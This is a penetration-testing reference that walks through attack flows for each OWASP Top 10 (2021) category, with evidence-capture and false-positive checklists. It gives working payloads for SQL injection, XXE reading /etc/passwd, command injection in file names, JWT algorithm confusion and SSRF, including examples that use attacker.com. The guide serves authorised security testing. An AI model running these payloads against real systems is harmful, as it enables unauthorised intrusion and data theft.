# OWASP Top 10 2021 — Detailed Attack Patterns & Test Techniques

Advanced testing patterns for OWASP Top 10 vulnerabilities with specific attack vectors, payload variations, and evidence capture strategies.

---

## A01: Broken Access Control — Attack Patterns

### Pattern 1: IDOR with Sequential IDs

**Attack Flow**:
1. Obtain own resource ID (e.g., `/users/123`)
2. Enumerate sequential IDs (121, 122, 124, 125)
3. Verify cross-user data access

**Evidence Capture**:
- Response time variance (timing attack)
- Data field exposure (PII in response)
- HTTP status codes (403 vs 404)

**False-Positive Elimination**:
- Confirm resource exists before testing
- Compare with authorized user's response
- Verify user isolation in response data

---

### Pattern 2: IDOR with UUID/Hash Brute-force

**Attack Flow**:
1. Collect multiple valid UUIDs from responses
2. Extract pattern (if UUID is partially predictable)
3. Generate adjacent/sequential UUIDs
4. Test 100+ combinations

**Payloads**:
```
/api/invoices/f47ac10b-58cc-4372-a567-0e02b2c3d479
/api/invoices/f47ac10b-58cc-4372-a567-0e02b2c3d47a  # Next UUID
/api/invoices/f47ac10b-58cc-4372-a567-0e02b2c3d47b
```

**Evidence**: Response contains unauthorized data (invoice amount, customer name)

---

### Pattern 3: Function-Level Access Control Bypass

**Attack Flow**:
1. Map all exposed endpoints (admin, user, guest views)
2. Test privilege escalation at function level
3. Access admin functions with user token

**Test Cases**:
- `GET /admin/users` (should 403)
- `POST /admin/settings/update` (should 403)
- `DELETE /admin/users/1` (should 403)

**Evidence**: Admin operations succeed without admin role

---

### Pattern 4: Parameter-Based Access Control

**Attack Flow**:
1. Intercept requests with user_id parameter
2. Modify user_id to target user
3. Verify ACL check on parameter value

**Payloads**:
```
GET /api/reports?user_id=1
GET /api/reports?user_id=2          # Lateral move
GET /api/reports?user_id=admin
GET /api/reports?user_id=null
GET /api/reports?user_id[]=1&user_id[]=2  # Array bypass
```

---

## A02: Cryptographic Failures — Attack Patterns

### Pattern 1: SSL/TLS Misconfiguration

**Test Techniques**:
1. Check certificate validity (expiration, hostname)
2. Test for weak ciphers (SSL 3.0, TLS 1.0)
3. Verify HSTS header presence
4. Test for HTTPS downgrade attacks

**Evidence Capture**:
- Cipher strength (nmap/testssl.sh output)
- Certificate CN mismatch
- Missing HSTS header

**Command**:
```bash
testssl.sh --full https://target.com
```

---

### Pattern 2: Insecure Crypto Algorithm Detection

**Attack Flow**:
1. Capture encrypted payloads
2. Identify encryption algorithm (ECB mode vulnerability)
3. Correlate identical plaintexts with ciphertext patterns

**Evidence**:
- ECB mode repeating blocks in ciphertext
- Weak algorithm identifiers in JWT headers

---

### Pattern 3: Insufficient Entropy in Tokens

**Test Techniques**:
1. Collect 100+ session tokens
2. Analyze entropy (Shannon entropy, chi-square test)
3. Predict next token value

**Evidence**:
```
Token 1: sess_abc123def456
Token 2: sess_abc123def457  (sequential increment)
Token 3: sess_abc123def458
```

---

## A03: Injection — Attack Patterns

### Pattern 1: Blind SQL Injection (Time-Based)

**Attack Flow**:
1. Inject delay-triggering payload
2. Measure response time differential
3. Extract data via binary search

**Payloads**:
```sql
' AND (SELECT COUNT(*) FROM users) > 0 AND SLEEP(5) --
' AND SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='a' AND SLEEP(5) --
' AND IF(SUBSTRING((SELECT password FROM users LIMIT 1),1,1)='a', SLEEP(5), 0) --
```

**Evidence**: 5+ second response delay on match

---

### Pattern 2: Second-Order SQL Injection

**Attack Flow**:
1. Store malicious payload in database
2. Retrieve and execute in different context
3. Trigger injection via display/export function

**Example**:
```
1. POST /user/profile { name: "' OR '1'='1" }
2. GET /user/profile → Stored payload echoed
3. POST /export/pdf → SQL injection triggered during export
```

---

### Pattern 3: XML External Entity (XXE) Injection

**Attack Flow**:
1. Upload/submit XML document
2. Define malicious external entity
3. Trigger entity resolution

**Payload**:
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>
```

**Evidence**: File contents in response

---

### Pattern 4: Command Injection with Output Redirection

**Attack Flow**:
1. Inject command separator (;, |, &&, ||)
2. Redirect output to web-accessible directory
3. Retrieve command execution output

**Payloads**:
```
file.zip; cat /etc/passwd > /var/www/html/output.txt
image.jpg | whoami > /tmp/output.txt
archive.tar.gz && id > /dev/shm/result.txt
```

---

## A04: Insecure Design — Attack Patterns

### Pattern 1: Account Lockout Bypass

**Attack Flow**:
1. Attempt 100 failed logins (triggers lockout)
2. Wait lockout duration
3. Verify account re-unlocks automatically

**Alternative**: Test for manual unlock requirement
```
After lockout: POST /admin/unlock/user1 → 403
```

---

### Pattern 2: CSRF Token Validation Gaps

**Attack Flow**:
1. Capture CSRF token from form
2. Test token reuse across requests
3. Test token invalidation on logout

**Test Cases**:
- Token valid across multiple requests (no invalidation)
- Token valid for different user
- Token with wrong HTTP method (POST token used in GET)

---

### Pattern 3: State Machine Bypass

**Attack Flow**:
1. Map state transitions (payment flow: cart → payment → confirmation)
2. Jump directly to final state
3. Verify state validation

**Example**:
```
1. Add item to cart
2. Skip payment, POST directly to /checkout/confirm
3. Verify payment processed
```

---

## A05: Security Misconfiguration — Attack Patterns

### Pattern 1: HTTP Methods Enabled Without Auth

**Test Techniques**:
1. Send OPTIONS request → Inspect Allowed methods
2. Send PUT/DELETE to protected resource
3. Test for unimplemented method auth checks

**Payload**:
```
OPTIONS /api/users/123 → Allow: GET,POST,PUT,DELETE,OPTIONS
PUT /api/users/123 {admin:true} → 200 OK (bypasses POST auth)
```

---

### Pattern 2: Backup File Exposure

**Attack Flow**:
1. Test for common backup patterns
2. Enumerate file extensions (.bak, .old, .backup, ~, .swp)
3. Download source code/config

**Payloads**:
```
/index.php.bak
/config.json.backup
/app.js~
/database.sql.old
```

---

### Pattern 3: Verbose Error Messages

**Attack Flow**:
1. Trigger various error conditions
2. Capture response details (stack traces, SQL errors, internal paths)
3. Extract system information

**Evidence**:
- Exception class names
- File paths (e.g., `/home/ubuntu/app/routes/users.js:42`)
- Framework/version details

---

## A06: Vulnerable & Outdated Components

### Pattern 1: Dependency Chain Exploitation

**Attack Flow**:
1. Enumerate dependencies (npm list, pip freeze)
2. Identify transitive vulnerabilities
3. Test if vulnerability exploitable in current context

**Example**:
- App uses express 4.17.0
- Express depends on lodash 4.17.15
- Lodash has CVE in prototype pollution
- Test: POST /upload { __proto__.admin: true }

---

## A07: Authentication Failures — Attack Patterns

### Pattern 1: Timing Attack on Password Validation

**Attack Flow**:
1. Measure response time for wrong vs. partial-correct password
2. Identify character-by-character validation
3. Extract password via timing differential

**Payloads**:
```
password: "a"        → 50ms
password: "password" → 200ms (correct prefix)
password: "passwordx" → 50ms (wrong)
```

---

### Pattern 2: MFA Bypass via OTP Rate Limiting

**Attack Flow**:
1. Trigger MFA for user account
2. Brute-force 6-digit OTP (1,000,000 combinations)
3. No rate limiting on OTP endpoint = feasible attack

**Mitigation Test**:
- Verify 429 Too Many Requests after 10 wrong attempts
- Verify exponential backoff or account lockout

---

### Pattern 3: Session Hijacking via Weak Cookie

**Attack Flow**:
1. Capture session cookie
2. Analyze entropy (timestamp + username = predictable)
3. Generate adjacent session tokens
4. Hijack other users' sessions

**Evidence**:
```
Session: SESS_1704067200_alice  (timestamp + username)
Predict: SESS_1704067260_bob    (timestamp + target user)
```

---

## A08: Data Integrity Failures

### Pattern 1: JWT Algorithm Confusion

**Attack Flow**:
1. Capture valid RS256 JWT (asymmetric)
2. Change algorithm header to HS256 (symmetric)
3. Sign with public key (known to attacker)
4. Server validates using public key as HMAC secret

**Payload**:
```
Before: {alg: "RS256", typ: "JWT"}.{user_id:1}.<signature>
After:  {alg: "HS256", typ: "JWT"}.{user_id:2}.<hmac(public_key)>
```

---

### Pattern 2: Object Deserialization RCE

**Attack Flow**:
1. Identify deserialization point (Java, Python pickle)
2. Craft gadget chain (e.g., CommonsCollections)
3. Serialize malicious object
4. Trigger execution

**Evidence**: Remote code execution capability

---

## A09: Logging & Monitoring Failures

### Pattern 1: Log Tampering Detection

**Test Techniques**:
1. Perform sensitive action → Log entry created
2. Modify log entry directly (if log storage accessible)
3. Verify log integrity check (cryptographic signature)

**Evidence**:
- HMAC mismatch on tampered logs
- Timestamp inconsistencies

---

### Pattern 2: Alert Evasion

**Attack Flow**:
1. Perform attack slower than detection threshold
2. Distribute requests across time/IPs
3. Verify alerts not triggered

**Evidence**: No security alert despite attack activity

---

## A10: Server-Side Request Forgery (SSRF)

### Pattern 1: DNS Rebinding Attack

**Attack Flow**:
1. Register attacker domain (attacker.com)
2. Set DNS TTL to 0
3. First lookup: attacker.com → attacker IP
4. Second lookup: attacker.com → 169.254.169.254 (AWS metSystemta)
5. Server caches IP, SSRF succeeds

**Defense Check**: Verify app doesn't follow redirects or re-resolves DNS

---

### Pattern 2: URL Scheme Abuse

**Attack Flow**:
1. Test non-HTTP schemes
2. File scheme access: file:///etc/passwd
3. FTP access to internal server: ftp://internal-server/sensitive.txt

**Payloads**:
```
file:///etc/passwd
file:///var/www/html/config.php
ftp://internal-server/data.zip
gopher://localhost:6379/stats
```

---

### Pattern 3: SSRF via Redirect

**Attack Flow**:
1. Control intermediate server
2. App fetches attacker.com
3. attacker.com redirects to localhost:8080/admin
4. Server follows redirect to internal resource

**Defense Check**: Verify app validates redirected URL against whitelist

---

## Evidence Capture Best Practices

1. **Screenshot/Log Everything**: Capture HTTP requests, responses, errors
2. **Timeline Documentation**: Note exact time of each action
3. **Reproducibility**: Document exact steps to reproduce
4. **False Positive Verification**: Confirm behavior is not application feature
5. **Impact Assessment**: Quantify business impact (data exposed, actions executed)

---

## False Positive Elimination Checklist

- ✓ Resource exists before testing
- ✓ Authorization state verified (logged in as correct user)
- ✓ Test performs expected action (not application feature)
- ✓ Response data is unauthorized (not intentionally shared)
- ✓ Timing measurements exclude network latency
- ✓ Payload encoding verified (not corrupted)
- ✓ No application-specific bypass explanations (e.g., "demo mode")
